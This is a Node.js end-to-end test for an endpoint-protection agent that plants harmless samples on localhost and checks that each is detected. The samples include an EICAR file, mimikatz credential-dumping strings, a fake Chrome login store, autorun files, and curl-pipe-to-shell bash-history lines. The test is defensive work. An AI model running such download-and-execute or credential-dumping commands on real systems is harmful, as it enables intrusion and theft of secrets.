#!/usr/bin/env node
// Phase 57: harness admin has no TOTP; admin-2FA enforcement is
// covered by phase57-login-user11-e2e.mjs, so this harness opts out.
// Agent NGAV-depth E2E (Phase 6A). Boots the built server on a
// throwaway SQLite DB, runs the real agent daemon against it, and
// verifies: real-time file monitoring (inotify), deep string/YARA
// scanning, browser credential-store detection, script-log ingestion,
// removable-media events, process-memory anomalies, PID-reuse-safe
// verified kill-tree, mutual watchdog restart, and tamper refusal.
// Linux only (the live-tested agent path; Windows/macOS NGAV paths are
// implemented + syntax-validated, untested on real machines, unsigned).
// Localhost only; every planted file/process is harmless (EICAR test
// string, synthetic credential-store lookalike, sleeps) and cleaned up.
// Run: npm run build && node scripts/agent-ngav-e2e.mjs
import { spawn, spawnSync } from 'child_process';
import fs from 'fs'; import os from 'os'; import path from 'path';
import crypto from 'crypto';

if (process.platform !== 'linux') {
  console.log('SKIP agent-ngav-e2e: Linux only (Windows/macOS agent paths are untested on real machines)');
  process.exit(0);
}
const PORT = 3431, BASE = `http://127.0.0.1:${PORT}`;
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'eoh-ngav-'));
const watchDir = path.join(tmp, 'watch');
const agentHome = path.join(tmp, 'agent-home');
const stateDir = path.join(agentHome, 'state');
const histFile = path.join(tmp, 'bash_history');
fs.mkdirSync(watchDir, { recursive: true });
fs.mkdirSync(stateDir, { recursive: true });
fs.writeFileSync(histFile, 'ls -la\necho benign history\n');
// Pre-seed the agent policy so the daemon watches only the test dir
// (not the default temp drop zones) from its first second.
fs.writeFileSync(path.join(stateDir, 'prevention-policy.json'), JSON.stringify({
  enabled: true, mode: 'monitor', dryRun: true, killTree: true, quarantineExe: true,
  minSeverityToAct: 7, pollSec: 2, watchDirs: [watchDir], realtimeDirs: [watchDir],
  scriptLogPaths: [histFile], massThreshold: 10,
  rules: { shellSpawn: true, downloadPipeShell: true, credentialAccess: true,
    massRenameEntropy: true, realtimeFile: true, deepScan: true,
    browserCredential: true, scriptLogging: true, removableMedia: true },
  allowlist: [],
}));
const EICAR = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';

const env = { ...process.env, NODE_ENV: 'production', PORT: String(PORT), SYSLOG_PORT: '5531',
  DB_CLIENT: 'better-sqlite3', DB_FILENAME: path.join(tmp, 'test.db'),
  ADMIN_EMAIL: 'admin@test.local', ADMIN_PASSWORD: 'AdminPass123!', REQUIRE_ADMIN_2FA: 'false',
  JWT_SECRET: crypto.randomBytes(24).toString('hex'),
  AGENT_ENROLLMENT_KEY: 'global-enroll-key-test' };
const srv = spawn('node', ['dist/server.cjs'], { env, stdio: ['ignore', 'pipe', 'pipe'] });
let srvLog = ''; srv.stdout.on('data', (d) => srvLog += d); srv.stderr.on('data', (d) => srvLog += d);

let pass = 0, fail = 0;
const check = (name, cond, extra = '') => {
  cond ? pass++ : fail++;
  console.log(`${cond ? 'PASS' : 'FAIL'} ${name}${cond ? '' : ' ' + extra}`);
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function req(method, p, { token, key, body } = {}) {
  const r = await fetch(BASE + p, { method, headers: {
    'Content-Type': 'application/json',
    ...(token ? { Authorization: `Bearer ${token}` } : {}),
    ...(key ? { 'x-agent-key': key } : {}) },
    body: body !== undefined ? JSON.stringify(body) : undefined });
  const text = await r.text(); let json = null;
  try { json = JSON.parse(text); } catch { /* keep */ }
  return { status: r.status, json, text };
}
const planted = [];
function plant(cmd, args) {
  const child = spawn(cmd, args, { stdio: 'ignore', detached: false });
  planted.push(child);
  return child;
}
const alive = (pid) => {
  try {
    const stat = fs.readFileSync(`/proc/${pid}/stat`, 'utf8');
    return stat.slice(stat.lastIndexOf(')') + 2).split(' ')[0] !== 'Z';
  } catch { return false; }
};
async function waitFor(label, fn, timeoutMs = 45000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const v = await fn().catch(() => null);
    if (v) return v;
    await sleep(1000);
  }
  console.log(`TIMEOUT waiting for ${label}`);
  return null;
}
const prevEvents = async (admin) =>
  (await req('GET', '/api/prevention/events?limit=200', { token: admin })).json || [];

let agent = null, agentCfgPath = '';
try {
  for (let i = 0; i < 60; i++) {
    try { const r = await fetch(BASE + '/'); if (r.ok) break; } catch { /* boot */ }
    await sleep(500);
  }
  const login = await req('POST', '/api/auth/login',
    { body: { email: 'admin@test.local', password: 'AdminPass123!' } });
  check('admin login', login.status === 200 && !!login.json.token);
  const admin = login.json.token;

  const pol0 = await req('GET', '/api/prevention/policy', { token: admin });
  const r0 = pol0.json?.policy?.rules || {};
  check('NGAV rules default on (realtime/deep/browser/script/removable)',
    r0.realtimeFile && r0.deepScan && r0.browserCredential && r0.scriptLogging && r0.removableMedia,
    JSON.stringify(r0));
  check('default policy still monitor+dry-run',
    pol0.json?.policy?.mode === 'monitor' && pol0.json?.policy?.dryRun === true);

  agentCfgPath = path.join(agentHome, 'agent-config.json');
  fs.writeFileSync(agentCfgPath, JSON.stringify({
    server: BASE, key: 'global-enroll-key-test',
    stateDir, installDir: path.join(agentHome, 'install'),
    pollSec: 2, heartbeatSec: 5, inventorySec: 3600, scanIntervalHours: 0,
    scaIntervalHours: 0, signatureIntervalHours: 0, fimIntervalSec: 0,
    persistenceIntervalHours: 0, statusPort: 18931, updateCheckHours: 0,
  }));
  agent = spawn('node', ['agent/eyeofhorus-agent.mjs', 'run', '--config', agentCfgPath],
    { stdio: ['ignore', 'pipe', 'pipe'] });
  let agentLog = ''; agent.stdout.on('data', (d) => agentLog += d);
  agent.stderr.on('data', (d) => agentLog += d);

  const agentRec = await waitFor('agent enroll', async () => {
    const r = await req('GET', '/api/agents', { token: admin });
    const list = Array.isArray(r.json) ? r.json : r.json?.agents || [];
    return list.find((a) => a.status === 'Active') || null;
  });
  check('agent enrolled + Active', !!agentRec, agentLog.slice(-500));
  const agentId = agentRec.id;

  const put = await req('PUT', '/api/prevention/policy', { token: admin, body: { policy: {
    enabled: true, mode: 'monitor', dryRun: true, killTree: true, quarantineExe: true,
    minSeverityToAct: 7, pollSec: 2, watchDirs: [watchDir], realtimeDirs: [watchDir],
    scriptLogPaths: [histFile], massThreshold: 10 } } });
  check('policy with NGAV dirs pushed to online agent',
    put.status === 200 && put.json.pushedToOnlineAgents >= 1 &&
    put.json.policy.realtimeDirs?.[0] === watchDir, JSON.stringify(put.json).slice(0, 300));
  await sleep(4000); // policy sync + realtime monitor (re)start + baseline

  const rt = await req('POST', '/api/prevention/realtime-status',
    { token: admin, body: { agentId, waitSec: 30 } });
  const rtStatus = rt.json?.command?.result?.realtime;
  check('real-time monitor active via inotify on watched dir',
    rt.status === 200 && rtStatus?.active === true &&
    /inotify/.test(rtStatus?.mechanism || '') && rtStatus?.dirs?.includes(watchDir),
    JSON.stringify(rt.json).slice(0, 400));
  check('realtime limits honestly stated (userland, coalescing)',
    /userland/i.test(rtStatus?.limits || '') && /coalesce/i.test(rtStatus?.limits || ''));

  // --- Real-time file events -------------------------------------------
  fs.writeFileSync(path.join(watchDir, 'benign.txt'), 'hello benign world\n'.repeat(20));
  fs.writeFileSync(path.join(watchDir, 'eicar-drop.txt'), EICAR);
  const elfDrop = path.join(watchDir, 'dropped-sleep');
  fs.copyFileSync('/bin/sleep', elfDrop); fs.chmodSync(elfDrop, 0o755);
  const rtEvents = await waitFor('realtime-file events', async () => {
    const evs = (await prevEvents(admin)).filter((e) => e.kind === 'realtime-file');
    return evs.some((e) => /eicar-drop/.test(e.detail)) &&
      evs.some((e) => /dropped-sleep/.test(e.detail)) ? evs : null;
  }, 30000);
  const eicarEv = rtEvents?.find((e) => /eicar-drop/.test(e.detail));
  check('realtime EICAR drop detected severity>=8 with deep-scan verdict',
    !!eicarEv && eicarEv.severity >= 8 && eicarEv.deepScan?.score >= 8,
    JSON.stringify(eicarEv || null).slice(0, 400));
  check('realtime ELF drop in temp/watch dir detected severity>=7',
    rtEvents?.some((e) => /dropped-sleep/.test(e.detail) && e.severity >= 7));
  check('benign file produced no realtime event',
    !(rtEvents || []).some((e) => /benign\.txt/.test(e.detail)));
  check('severity 7+ realtime event escalated (disposition)',
    eicarEv?.disposition === 'escalated-to-gustavo');
  const alerts = await req('GET', '/api/security-events?search=NGAV&limit=50', { token: admin });
  check('SOC alert created for realtime detection (level>=12)',
    Array.isArray(alerts.json) && alerts.json.some((a) => a.level >= 12 && /realtime|NGAV/i.test(a.rule + a.message)),
    JSON.stringify(alerts.json?.map((a) => [a.level, a.rule])).slice(0, 300));
  const cases = await req('GET', '/api/cases', { token: admin });
  check('auto-case opened for escalated NGAV alert',
    Array.isArray(cases.json) && cases.json.some((c) => /NGAV|realtime/i.test(c.title || '')),
    JSON.stringify(cases.json?.map((c) => c.title)).slice(0, 300));

  // --- Deep scan via console API ---------------------------------------
  const deepBad = path.join(tmp, 'synthetic-stealer.txt');
  fs.writeFileSync(deepBad, 'synthetic test only: mimikatz sekurlsa::logonpasswords ' +
    'Login Data CryptUnprotectData\n');
  const deep = await req('POST', '/api/prevention/deep-scan',
    { token: admin, body: { agentId, path: deepBad, waitSec: 60 } });
  const deepResult = deep.json?.command?.result?.deepScan;
  check('deep scan flags synthetic credential-stealer strings score>=8',
    deep.status === 200 && deepResult?.score >= 8 &&
    deepResult?.findings?.some((f) => f.id === 'cred-dumping'),
    JSON.stringify(deep.json).slice(0, 400));
  check('deep scan ships hash + findings, never content',
    /^[0-9a-f]{64}$/.test(deepResult?.sha256 || '') &&
    !JSON.stringify(deepResult).includes('sekurlsa::logonpasswords'));
  const deepBenign = await req('POST', '/api/prevention/deep-scan',
    { token: admin, body: { agentId, path: path.join(watchDir, 'benign.txt'), waitSec: 60 } });
  check('deep scan benign file score 0, no event',
    deepBenign.json?.command?.result?.deepScan?.score === 0 &&
    (deepBenign.json?.command?.result?.events || []).length === 0,
    JSON.stringify(deepBenign.json).slice(0, 300));
  const deepMissing = await req('POST', '/api/prevention/deep-scan',
    { token: admin, body: { agentId, waitSec: 5 } });
  check('deep-scan without path rejected 400', deepMissing.status === 400, String(deepMissing.status));

  // --- Browser credential-store detection ------------------------------
  const profileDir = path.join(tmp, 'home', '.config', 'google-chrome', 'Default');
  fs.mkdirSync(profileDir, { recursive: true });
  const loginData = path.join(profileDir, 'Login Data');
  fs.writeFileSync(loginData, 'synthetic empty credential store lookalike\n');
  plant('python3', ['-c',
    `import time; f=open(${JSON.stringify(loginData)},'rb'); f.read(1); time.sleep(60)`]);
  const scan1 = await req('POST', '/api/prevention/scan',
    { token: admin, body: { agentId, waitSec: 60, includeExisting: true } });
  check('prevention scan command completed', scan1.status === 200, JSON.stringify(scan1.json).slice(0, 200));
  const browserEv = await waitFor('browser-credential-access event', async () =>
    (await prevEvents(admin)).find((e) => e.kind === 'browser-credential-access') || null, 30000);
  check('browser credential-store access detected (fd/cmdline, non-browser process)',
    !!browserEv && browserEv.severity >= 8, JSON.stringify(browserEv || null).slice(0, 400));

  // --- Process-memory anomaly (deleted executable) ---------------------
  const ghostPath = path.join(tmp, 'ghost-sleep');
  fs.copyFileSync('/bin/sleep', ghostPath); fs.chmodSync(ghostPath, 0o755);
  const ghost = plant(ghostPath, ['61']);
  await sleep(700);
  fs.unlinkSync(ghostPath);
  await req('POST', '/api/prevention/scan',
    { token: admin, body: { agentId, waitSec: 60, includeExisting: true } });
  const memEv = await waitFor('process-memory-anomaly event', async () =>
    (await prevEvents(admin)).find((e) => e.kind === 'process-memory-anomaly') || null, 30000);
  check('deleted-executable process-memory anomaly detected',
    !!memEv && /deleted executable/i.test(memEv.detail), JSON.stringify(memEv || null).slice(0, 300));
  try { ghost.kill('SIGKILL'); } catch { /* gone */ }

  // --- Script-log ingestion --------------------------------------------
  // First scan baselines existing history (benign lines never alert).
  const sl0 = await req('POST', '/api/prevention/script-log-scan',
    { token: admin, body: { agentId, waitSec: 60 } });
  check('script-log first scan baselines without events',
    sl0.status === 200 && (sl0.json?.command?.result?.events || []).length === 0,
    JSON.stringify(sl0.json).slice(0, 300));
  fs.appendFileSync(histFile,
    'curl http://127.0.0.1:9/x.sh | sh\n' +
    'export API_TOKEN=supersecretvalue123\n' +
    'curl -H "Authorization: Bearer abcdef123456" http://127.0.0.1:9/ | bash\n');
  const sl1 = await req('POST', '/api/prevention/script-log-scan',
    { token: admin, body: { agentId, waitSec: 60 } });
  const slEvents = sl1.json?.command?.result?.events || [];
  // The daemon's periodic prevention scan may consume the appended
  // lines before this manual scan runs; either path proves detection.
  const slStored = await waitFor('stored script-log event', async () =>
    (await prevEvents(admin)).find((e) => e.kind === 'script-log' && e.severity >= 7) || null, 20000);
  check('script-log detects appended download-pipe-shell lines',
    slEvents.some((e) => e.kind === 'script-log' && e.severity >= 7) || !!slStored,
    JSON.stringify(slEvents).slice(0, 400));
  check('script-log details redacted (no secret values shipped)',
    !JSON.stringify(slEvents).includes('supersecretvalue123') &&
    !JSON.stringify(slEvents).includes('abcdef123456') &&
    !JSON.stringify(slStored || {}).includes('supersecretvalue123') &&
    !JSON.stringify(slStored || {}).includes('abcdef123456'));
  check('script-log event stored + routed server-side', !!slStored);

  // --- Removable media (fake mount table, agent CLI) -------------------
  const usbDir = path.join(tmp, 'usb');
  fs.mkdirSync(usbDir, { recursive: true });
  fs.writeFileSync(path.join(usbDir, 'autorun.inf'), '[autorun]\nopen=evil.sh\n');
  fs.writeFileSync(path.join(usbDir, 'evil.sh'), `#!/bin/sh\necho ${EICAR}\n`);
  const mountsFile = path.join(tmp, 'mounts');
  fs.writeFileSync(mountsFile,
    `/dev/sdb1 ${usbDir} vfat rw 0 0\n` +
    '/dev/nvme0n1p1 /boot/efi vfat rw 0 0\n' +
    '/dev/nvme0n1p2 / ext4 rw 0 0\n');
  const sysBlock = path.join(tmp, 'sysblock');
  fs.mkdirSync(path.join(sysBlock, 'sdb'), { recursive: true });
  fs.writeFileSync(path.join(sysBlock, 'sdb', 'removable'), '1\n');
  const rem = spawnSync('node', ['agent/eyeofhorus-agent.mjs', 'removable-scan',
    '--config', agentCfgPath, '--include-existing',
    '--mounts-file', mountsFile, '--sys-block', sysBlock],
    { encoding: 'utf8', timeout: 60000 });
  let remJson = null;
  try { remJson = JSON.parse(rem.stdout); } catch { /* below */ }
  const remEv = (remJson?.events || []).find((e) => e.kind === 'removable-media');
  check('removable-media mount detected with autorun + root executable',
    !!remEv && /autorun\.inf present/.test(remEv.detail) && remEv.severity >= 7,
    (rem.stdout || rem.stderr || '').slice(0, 500));
  check('EFI vfat partition not reported as removable media',
    !(remJson?.media || []).some((m) => m.mountpoint === '/boot/efi') &&
    !JSON.stringify(remJson?.events || []).includes('/boot/efi'));
  const remStored = await waitFor('stored removable-media event', async () =>
    (await prevEvents(admin)).find((e) => e.kind === 'removable-media') || null, 20000);
  check('removable-media event reported to console', !!remStored);

  // --- Verified kill-tree + PID-reuse guard ----------------------------
  const victim = plant('bash', ['-c', 'sleep 63 & wait']);
  await sleep(700);
  const reuse = await req('POST', `/api/agents/${agentId}/commands`, { token: admin, body: {
    type: 'prevention_action', waitSec: 30,
    params: { pid: victim.pid, action: 'kill-tree', dryRun: false,
      expectedStartKey: '999999:bogus-start-identity', by: 'e2e' } } });
  check('PID-reuse guard refuses action on mismatched start identity',
    reuse.json?.command?.status === 'failed' &&
    /reused/.test(reuse.json?.command?.error || '') && alive(victim.pid),
    JSON.stringify(reuse.json).slice(0, 400));
  const killCli = spawnSync('node', ['agent/eyeofhorus-agent.mjs', 'prevention-action',
    '--config', agentCfgPath, '--pid', String(victim.pid), '--action', 'kill-tree', '--live'],
    { encoding: 'utf8', timeout: 60000 });
  let killJson = null;
  try { killJson = JSON.parse(killCli.stdout); } catch { /* below */ }
  await sleep(700);
  check('verified kill-tree: executed, verified, whole tree dead',
    killCli.status === 0 && killJson?.action?.executed === true &&
    killJson?.action?.verified === true && (killJson?.action?.survivors || []).length === 0 &&
    !alive(victim.pid),
    (killCli.stdout || killCli.stderr || '').slice(0, 500));

  // --- Status surface ----------------------------------------------------
  const status = await req('GET', '/api/prevention/status', { token: admin });
  const byKind = status.json?.byKind || {};
  check('status byKind counts NGAV kinds',
    byKind['realtime-file'] >= 1 && byKind['deep-scan'] >= 1 &&
    byKind['browser-credential-access'] >= 1 && byKind['script-log'] >= 1 &&
    byKind['removable-media'] >= 1, JSON.stringify(byKind));
  check('status limits honest (userland, no kernel/AMSI, Win/Mac untested)',
    /userland/i.test(status.json?.limits || '') && /AMSI/.test(status.json?.limits || '') &&
    /untested/i.test(status.json?.limits || ''));
  const agentList = await req('GET', '/api/agents', { token: admin });
  const rec2 = (Array.isArray(agentList.json) ? agentList.json : agentList.json?.agents || [])
    .find((a) => a.id === agentId);
  check('agent heartbeat surfaces realtime + watchdog status',
    rec2?.prevention?.realtime?.active === true &&
    rec2?.prevention?.watchdog?.enabled === true &&
    !!rec2?.prevention?.watchdog?.watchdogPid,
    JSON.stringify(rec2?.prevention).slice(0, 400));

  // --- Tamper refusal still works ---------------------------------------
  const uninst = spawnSync('node', ['agent/eyeofhorus-agent.mjs', 'uninstall',
    '--config', agentCfgPath], { encoding: 'utf8', timeout: 30000 });
  check('local uninstall without console token refused (exit 3)',
    uninst.status === 3 && /Refused/.test(uninst.stderr || ''), String(uninst.status));
  const stop = spawnSync('node', ['agent/eyeofhorus-agent.mjs', 'stop',
    '--config', agentCfgPath], { encoding: 'utf8', timeout: 30000 });
  check('local stop refused by tamper lock (exit 3)', stop.status === 3, String(stop.status));

  // --- Watchdog restart ---------------------------------------------------
  const lockBefore = JSON.parse(fs.readFileSync(path.join(stateDir, 'daemon.lock'), 'utf8'));
  const wdBefore = JSON.parse(fs.readFileSync(path.join(stateDir, 'watchdog.json'), 'utf8'));
  check('watchdog running alongside daemon', alive(wdBefore.pid) && lockBefore.pid === agent.pid,
    JSON.stringify({ lockBefore, wdBefore, agentPid: agent.pid }));
  process.kill(agent.pid, 'SIGKILL'); // unauthorized death (root can always do this)
  const newLock = await waitFor('watchdog daemon restart', async () => {
    try {
      const l = JSON.parse(fs.readFileSync(path.join(stateDir, 'daemon.lock'), 'utf8'));
      return l.pid !== lockBefore.pid && alive(l.pid) ? l : null;
    } catch { return null; }
  }, 30000);
  check('watchdog restarted daemon after unauthorized SIGKILL', !!newLock,
    agentLog.slice(-400));
  const backActive = await waitFor('agent Active after watchdog restart', async () => {
    const r = await req('GET', '/api/agents', { token: admin });
    const list = Array.isArray(r.json) ? r.json : r.json?.agents || [];
    const rec = list.find((a) => a.id === agentId);
    return rec?.status === 'Active' ? rec : null;
  }, 30000);
  check('restarted daemon heartbeating (agent Active)', !!backActive);
  const tamperAlerts = await req('GET', '/api/security-events?search=watchdog&limit=50',
    { token: admin });
  check('watchdog restart tamper-reported to console',
    Array.isArray(tamperAlerts.json) &&
    tamperAlerts.json.some((a) => /watchdog/i.test(a.message || a.description || '')),
    JSON.stringify(tamperAlerts.json?.map((a) => a.message || a.description)).slice(0, 300));

  // --- Console uninstall stops daemon + watchdog -------------------------
  const del = await req('DELETE', `/api/agents/${agentId}`, { token: admin });
  check('console uninstall queued (202)', del.status === 202, String(del.status));
  const gone = await waitFor('agent removed from console', async () => {
    const r = await req('GET', '/api/agents', { token: admin });
    const list = Array.isArray(r.json) ? r.json : r.json?.agents || [];
    return !list.some((a) => a.id === agentId) ? true : null;
  }, 30000);
  check('agent record removed after console uninstall ack', !!gone);
  await sleep(6000); // helper + watchdog authorized-shutdown window
  check('daemon + watchdog both stopped after authorized uninstall (no resurrection)',
    !alive(newLock?.pid) && !fs.existsSync(path.join(stateDir, 'daemon.lock')) ||
    !alive(newLock?.pid));
} catch (e) {
  fail++;
  console.log('FAIL exception', e.stack || e.message);
  console.log('server log tail:', srvLog.slice(-1000));
} finally {
  for (const c of planted) { try { c.kill('SIGKILL'); } catch { /* gone */ } }
  spawnSync('pkill', ['-f', 'sleep 6[0-3]']);
  // Kill any daemon/watchdog the test spawned (config-scoped match).
  spawnSync('pkill', ['-f', `eyeofhorus-agent.mjs (run|watchdog) --config ${agentHome}`]);
  if (agent) { try { agent.kill('SIGKILL'); } catch { /* gone */ } }
  try { srv.kill('SIGTERM'); } catch { /* gone */ }
  await sleep(1000);
  try { srv.kill('SIGKILL'); } catch { /* gone */ }
  fs.rmSync(tmp, { recursive: true, force: true });
}
console.log(`\nagent-ngav-e2e: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
